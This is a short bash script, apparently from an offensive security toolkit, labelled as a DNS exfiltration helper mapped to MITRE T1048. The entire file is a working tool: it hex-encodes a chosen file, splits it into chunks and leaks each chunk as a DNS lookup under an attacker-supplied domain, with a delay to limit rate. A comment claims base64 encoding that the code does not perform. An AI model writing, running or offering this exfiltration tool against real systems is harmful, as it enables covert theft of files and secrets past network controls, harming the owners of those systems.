#!/usr/bin/env bash
# Script: DNS Exfiltration
# Role: Exfiltration
# MITRE: T1048
# Description: Helper for DNS exfiltration (manual or tools)
# Usage: ./dns-exfil.sh <file> <domain_server>

set -euo pipefail

# Colors
GREEN='\033[0;32m'
NC='\033[0m'

log_info() { echo -e "${GREEN}[INFO]${NC} $1"; }

main() {
    if [ $# -lt 2 ]; then
        echo "Usage: $0 <file> <domain_server>"
        exit 1
    fi
    
    local file="$1"
    local domain="$2"
    
    if ! command -v xxd &> /dev/null; then
        echo "Error: xxd not found."
        exit 1
    fi
    
    log_info "Starting manual DNS exfiltration of $file to $domain..."
    log_info "Encoding file..."
    
    # Hex encode + base64 + split into chunks
    # Note: This is an example logic, real world needs robust handling
    
    cat "$file" | xxd -p | tr -d '\n' | while read -n 30 chunk; do
        if [ -n "$chunk" ]; then
            echo "Querying: ${chunk}.${domain}"
            host -t A "${chunk}.${domain}" || true
            sleep 0.5 # Rate limit
        fi
    done
    
    log_info "Exfiltration sequence complete."
}

main "$@"
